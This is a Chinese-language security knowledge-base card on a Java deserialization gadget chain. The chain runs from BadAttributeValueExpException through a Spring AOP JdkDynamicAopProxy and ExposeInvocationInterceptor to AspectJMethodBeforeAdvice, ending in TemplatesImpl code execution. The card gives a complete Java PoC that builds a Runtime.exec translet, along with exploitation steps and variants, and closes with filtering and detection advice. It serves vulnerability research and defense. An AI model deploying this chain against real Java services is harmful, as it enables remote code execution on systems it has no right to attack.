---
id: web-java-deser-spring-aop-exposeinvocation-arbitrary-noarg-method
title: Spring AOP AspectJMethodBeforeAdvice + ExposeInvocationInterceptor 链：BadAttributeValueExpException 触发任意无参方法调用
type: scenario
domain: web
path: web/java/deserialization
technique: spring-aop-exposeinvocation-arbitrary-noarg-method
tags:
- java
- deserialization
- spring
- aop
- aspectj
- jdk-proxy
- templatesimpl
- gadget-chain
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:29:40+08:00'
  notes: 已对照原文全部9张图片核对：AdvisedSupport.getInterceptorsAndDynamicInterceptionAdvice→DefaultAdvisorAdapterRegistry.getInterceptors、ReflectiveMethodInvocation.proceed、AbstractAspectJAdvice.invokeAdviceMethodWithGivenArgs(参数0时actualArgs=null，反射调用aspectJAdviceMethod)、transient Method readObject恢复、ExposeInvocationInterceptor必须在advice之前注册（图07-08报错与thread-local实现）均与原文一致；图09显示原文EXP本地弹计算器成功，端到端成立。dedup 与 jdk17-templatesimpl-chain 判 likely_duplicate，但触发点(BAVE vs EventListenerList)、advice类型(MethodBeforeAdvice vs AroundAdvice)、拓扑与sink(newTransformer vs getOutputProperties)均不同，且原文另有 methodbeforeadvice-priorityqueue 卡为PriorityQueue触发，按库内按组合分卡惯例保留；与1178在17629被reject的AspectJAroundAdvice草稿相比，本卡有原文端到端成功证据，而1178草稿自述整链未打通，取舍自洽。原文未写受影响版本，未设置affected_versions；PoC未在仓库环境执行。
url: /docs/web/java/deserialization/web-java-deser-spring-aop-exposeinvocation-arbitrary-noarg-method/
draft: false
kb_aliases:
- SpringAop 新链
- AspectJMethodBeforeAdvice 任意无参方法调用
- ExposeInvocationInterceptor
- JdkDynamicAopProxy toString 触发
- SingletonAspectInstanceFactory
- Spring AOP TemplatesImpl 链
---

## 一句话结论

当原生反序列化 classpath 含 spring-aop/aspectjweaver 时，可把 `AspectJMethodBeforeAdvice`、`ExposeInvocationInterceptor` 与 `JdkDynamicAopProxy` 组合成一条通用链：`BadAttributeValueExpException.readObject` 对 val 调用 `toString()` 进入代理，`JdkDynamicAopProxy` 把方法派发进 advice 拦截链，`AspectJMethodBeforeAdvice.before()` 最终反射调用 `SingletonAspectInstanceFactory` 所持单例对象的任意无参方法，例如 `TemplatesImpl.newTransformer()`，加载 translet 字节码执行命令。

## 原理

- `JdkDynamicAopProxy` 是 JDK 动态代理的 InvocationHandler，代理对象上任意方法调用都会进入其 `invoke`：
  - 取 `targetSource.getTarget()` 与 targetClass，再从 `AdvisedSupport.getInterceptorsAndDynamicInterceptionAdvice(method, targetClass)` 取该方法的拦截链；
  - 链为空时直接 `AopUtils.invokeJoinpointUsingReflection(target, method, args)` 反射调用目标；链非空时构造 `ReflectiveMethodInvocation` 并 `proceed()` 逐层执行拦截器，执行完所有拦截器后才反射调用 joinpoint（target 的方法）。
- `DefaultAdvisorChainFactory` 遍历 `AdvisedSupport.getAdvisors()`，每个 Advisor 经 `DefaultAdvisorAdapterRegistry.getInterceptors(advisor)` 适配：advice 本身是 `MethodInterceptor` 就直接入链，`MethodBeforeAdvice` 等由对应 adapter 包装（如 `MethodBeforeAdviceInterceptor`）。`AdvisedSupport.addAdvice(Advice)` 会把非 Advisor 的 advice 包成 `DefaultPointcutAdvisor`（Pointcut.TRUE），因此对本链中代理对象的任意方法都生效。
- advice 如何变成反射调用：`AspectJMethodBeforeAdvice.before()` → `AbstractAspectJAdvice.invokeAdviceMethod(...)` → `invokeAdviceMethodWithGivenArgs(args)`：若 advice 方法参数个数为 0，`actualArgs` 置为 null；`makeAccessible` 后执行 `aspectJAdviceMethod.invoke(aspectInstanceFactory.getAspectInstance(), actualArgs)`。即“调用哪个方法”和“在哪个对象上调用”完全由序列化字段决定。
- `aspectJAdviceMethod` 是 transient 字段，readObject 时由 `this.declaringClass.getMethod(this.methodName, this.parameterTypes)` 恢复；`declaringClass`、`methodName`、`parameterTypes` 均可随对象图序列化控制，等价于携带任意 `Method`。
- 关键坑：`getJoinPointMatch()` 会先调 `ExposeInvocationInterceptor.currentInvocation()`。若拦截链里没有 `ExposeInvocationInterceptor`，advice 执行时抛 `IllegalStateException: No MethodInvocation found: Check that an AOP invocation is in progress ...`。因此必须把 `ExposeInvocationInterceptor` 注册在 advice 之前（拦截链按注册顺序执行，它把当前 `MethodInvocation` 放进 thread-local，`proceed()` 后恢复）。原文即先 `addAdvice(interceptor)` 再 `addAdvice(advice)`。
- 参数为何只能是“无参”：advice 参数绑定 `argBinding` 依赖 `getJoinPointMatch()`，而 `ProxyMethodInvocation#getUserAttribute(expression)` 所需的 user attribute 在序列化路径上没有可控 setter；拿不到 `jpMatch` 时参数数组只能全空。因此这条链实际是“任意无参方法调用”（advice 方法参数个数为 0 时 args 直接置 null）。
- 调用对象（aspect instance）来源：`AspectInstanceFactory` 各实现中，`SimpleAspectInstanceFactory`（反射无参构造）、`SimpleBeanFactoryAwareAspectInstanceFactory`（beanFactory.getBean）、`SimpleJndiBeanFactory`（JNDI/bean 查找）不可序列化或依赖运行上下文，只有 `SingletonAspectInstanceFactory` 可序列化并把持有的单例对象原样返回——所以需要一个预先构造好的可序列化“执行对象”，如 `TemplatesImpl`。
- 触发点：`BadAttributeValueExpException.readObject` 会对非 String 的 val 调用 `toString()`（旧 JDK 行为；JDK15 起 val 字段为 String，该触发失效，可换 EventListenerList 等 toString 触发点）。val 放一个实现 `Serializable` 接口的 JDK 代理，其 InvocationHandler 是配置好 advice 链的 `JdkDynamicAopProxy`；`toString()` 进入 `JdkDynamicAopProxy.invoke` 后依次执行 ExposeInvocationInterceptor、MethodBeforeAdviceInterceptor，advice 调用 `TemplatesImpl.newTransformer()`，`defineTransletClasses` 加载 `_bytecodes` 中的 translet 类并执行，完成 RCE。

## 触发条件

- 目标存在可控的 Java 原生反序列化入口。
- classpath 含 spring-aop 与 aspectjweaver（`AspectJMethodBeforeAdvice`/`AbstractAspectJAdvice`、`ExposeInvocationInterceptor`、`JdkDynamicAopProxy`、`AdvisedSupport` 可用）。
- `BadAttributeValueExpException` 触发可用的旧 JDK（或换用其它仍会在 readObject 中调用 toString 的触发点）。
- 存在可序列化的无参方法 sink 实例（如 `TemplatesImpl`；高版本 JDK 需先处理模块对反射写字段/加载的限制）。
- 反序列化过滤器未拦截 Spring AOP 类、JDK 代理与 `TemplatesImpl`。

## 利用步骤

1. 构造 aspect 实例：`TemplatesImpl`（Javassist 生成继承 `AbstractTranslet` 的字节码，填入 `_bytecodes`、`_name`）。
2. `Method m = TemplatesImpl.class.getMethod("newTransformer");` 构造 `AspectJMethodBeforeAdvice advice = new AspectJMethodBeforeAdvice(m, new AspectJExpressionPointcut(), new SingletonAspectInstanceFactory(templates));`
3. 反射创建 `ExposeInvocationInterceptor`（构造器非 public，`getDeclaredConstructors()[0]` + `setAccessible(true)`）。
4. `AdvisedSupport advisedSupport = new AdvisedSupport(); advisedSupport.addAdvice(interceptor); advisedSupport.addAdvice(advice);`（顺序不能反）。
5. 反射构造 `JdkDynamicAopProxy(advisedSupport)` 作为 InvocationHandler，`Proxy.newProxyInstance` 生成实现 `Serializable` 接口的代理。
6. 反射把该代理写进 `BadAttributeValueExpException` 的 `val` 字段，序列化后发送。
7. 目标端反序列化：`val.toString()` → 代理 invoke → 拦截链 → advice → `TemplatesImpl.newTransformer()` → 命令执行。

## PoC

```java
public static void main(String[] args) throws Exception {
    SingletonAspectInstanceFactory factory = new SingletonAspectInstanceFactory(makeTemplatesImpl("open -a Calculator"));
    Method m = TemplatesImpl.class.getMethod("newTransformer");
    AspectJMethodBeforeAdvice advice = new AspectJMethodBeforeAdvice(m, new AspectJExpressionPointcut(), factory);

    Constructor<?> c = ExposeInvocationInterceptor.class.getDeclaredConstructors()[0];
    c.setAccessible(true);
    ExposeInvocationInterceptor interceptor = (ExposeInvocationInterceptor) c.newInstance();

    AdvisedSupport advisedSupport = new AdvisedSupport();
    advisedSupport.addAdvice(interceptor);   // 必须先注册，链式调用先执行
    advisedSupport.addAdvice(advice);

    Constructor<?> constructor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy")
            .getConstructor(AdvisedSupport.class);
    constructor.setAccessible(true);
    InvocationHandler handler = (InvocationHandler) constructor.newInstance(advisedSupport);
    Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Serializable.class}, handler);
    BadAttributeValueExpException val = new BadAttributeValueExpException(null);
    Util.setFieldValue(val, "val", proxy);
    Util.ser(val);
}

public static Object makeTemplatesImpl(String cmd) throws Exception {
    ClassPool pool = ClassPool.getDefault();
    CtClass clazz = pool.makeClass("a");
    CtClass superClass = pool.get(AbstractTranslet.class.getName());
    clazz.setSuperclass(superClass);
    CtConstructor constructor = new CtConstructor(new CtClass[]{}, clazz);
    constructor.setBody("Runtime.getRuntime().exec(\"" + cmd + "\");");
    clazz.addConstructor(constructor);
    byte[][] bytes = new byte[][]{clazz.toBytecode()};
    TemplatesImpl templates = TemplatesImpl.class.newInstance();
    Util.setFieldValue(templates, "_bytecodes", bytes);
    Util.setFieldValue(templates, "_name", "test");
    return templates;
}
```

说明：原文在本地弹计算器验证成功；PoC 未在本仓库环境执行。若目标为高版本 JDK，`BadAttributeValueExpException` 触发需替换（见变体与关联），`TemplatesImpl` 反射写字段也需模块绕过处理。

## 变体与关联

- 触发点变体：JDK15+ `BadAttributeValueExpException` 的 val 为 String，toString 触发失效，可换成 `EventListenerList → UndoManager.toString → Vector.toString` 等仍在 readObject 中调用 toString 的入口。
- advice 类型变体：`AspectJAfterAdvice`、`AspectJAroundAdvice`、`AspectJAfterReturningAdvice`、`AspectJAfterThrowingAdvice` 同为 `AbstractAspectJAdvice` 子类，均可反射调用方法；`AspectJMethodBeforeAdvice` 配 `MethodBeforeAdviceInterceptor` 链条最短。
- sink 变体：任意无参方法，如 `TemplatesImpl.newTransformer`、预先配置好命令的 `ProcessBuilder.start()`、各类 getter；静态方法同样可调（`Method.invoke` 忽略实例参数）。
- 工厂边界：`SimpleAspectInstanceFactory` 若能序列化即可反射无参构造打 `ClassPathXmlApplicationContext`，`SimpleJndiBeanFactory` 若能序列化可打 JNDI——原文明确指出二者不可序列化，本链可利用范围受“可序列化单例对象”限制。
- 关联卡片：[[web-java-deser-spring-aop-methodbeforeadvice-priorityqueue-arbitrary-method]]（同一 `AspectJMethodBeforeAdvice` 基元，但用 PriorityQueue 比较器触发、pointcut 绑定有参静态方法 sink）；[[web-java-deser-spring-aop-jdk17-templatesimpl-chain]]（`AspectJAroundAdvice` + 双层代理 + EventListenerList 触发 `getOutputProperties`）；[[web-java-deserialization-spring-aop-parameterized-advice-gadget]]（`Hashtable.equals` 触发有参调用 `ClassPathXmlApplicationContext`）；[[web-java-deserialization-jackson-pojonode-spring-aop-templatesimpl-jdk17]]（POJONode getter 经代理直接反射 `getOutputProperties`，无 advice 层）。

## 检测与防御

- 禁止对不可信数据使用 Java 原生反序列化；必须使用时用 JEP 290 `ObjectInputFilter` 做类白名单，拒绝 `org.springframework.aop.*`、`AspectJ*Advice`、`ExposeInvocationInterceptor`、`JdkDynamicAopProxy`、`TemplatesImpl`。
- 移除业务不需要的 `spring-boot-starter-aop`/aspectjweaver 依赖，缩小 gadget 面。
- 检测：反序列化流量中出现上述类名或 `AC ED 00 05` 后跟 Spring AOP 类描述符；运行期动态代理实现 `Serializable` 接口；`TemplatesImpl.defineTransletClasses` 附近的反射调用栈与动态类定义。
